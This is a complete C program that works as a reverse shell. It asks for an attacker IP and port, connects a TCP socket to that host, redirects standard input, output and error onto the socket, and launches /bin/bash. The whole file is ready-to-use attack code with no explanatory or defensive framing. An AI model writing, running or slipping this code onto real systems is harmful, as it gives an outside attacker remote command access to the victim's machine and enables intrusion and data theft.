#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <netinet/ip.h>
#include <arpa/inet.h>
#include <sys/socket.h>

void get_attacker_ip(char *ip, size_t size) {
    printf("Introduce your Attacker IP: ");
    fgets(ip, size, stdin);
}

int get_attacker_port() {
    printf("Introduce your Attacker Port: ");
    int port;
    scanf("%d", &port);
    return port;
}

struct sockaddr_in get_socket_address(char ip[], int *port) {
    struct sockaddr_in target_address;
    target_address.sin_family = AF_INET;
    target_address.sin_port = htons(*port);
    inet_aton(ip, &target_address.sin_addr);
    return target_address;
}

int get_socket_fd() {
    int socket_fd = socket(AF_INET, SOCK_STREAM, 0);
    return socket_fd;
}

void connect_socket(int *socket_fd, struct sockaddr *target_address, size_t target_address_size) {
    connect(*socket_fd, target_address, target_address_size);
}

void duplicate_file_descriptors(int *socket_fd) {
    for (int i = 0 ; i < 3; i++) {
        dup2(*socket_fd, i);
    }
}

void spawn_shell_process() {
    execve("/bin/bash", NULL, NULL);
}

int main(int argc, char *argv[]) {
    char ip[100];
    get_attacker_ip(ip, sizeof(ip));
    int port = get_attacker_port();
    struct sockaddr_in address = get_socket_address(ip, &port);
    int socket_fd = get_socket_fd();
    connect_socket(&socket_fd, (struct sockaddr *)&address, sizeof(address));
    duplicate_file_descriptors(&socket_fd);
    spawn_shell_process();

    return 0;
}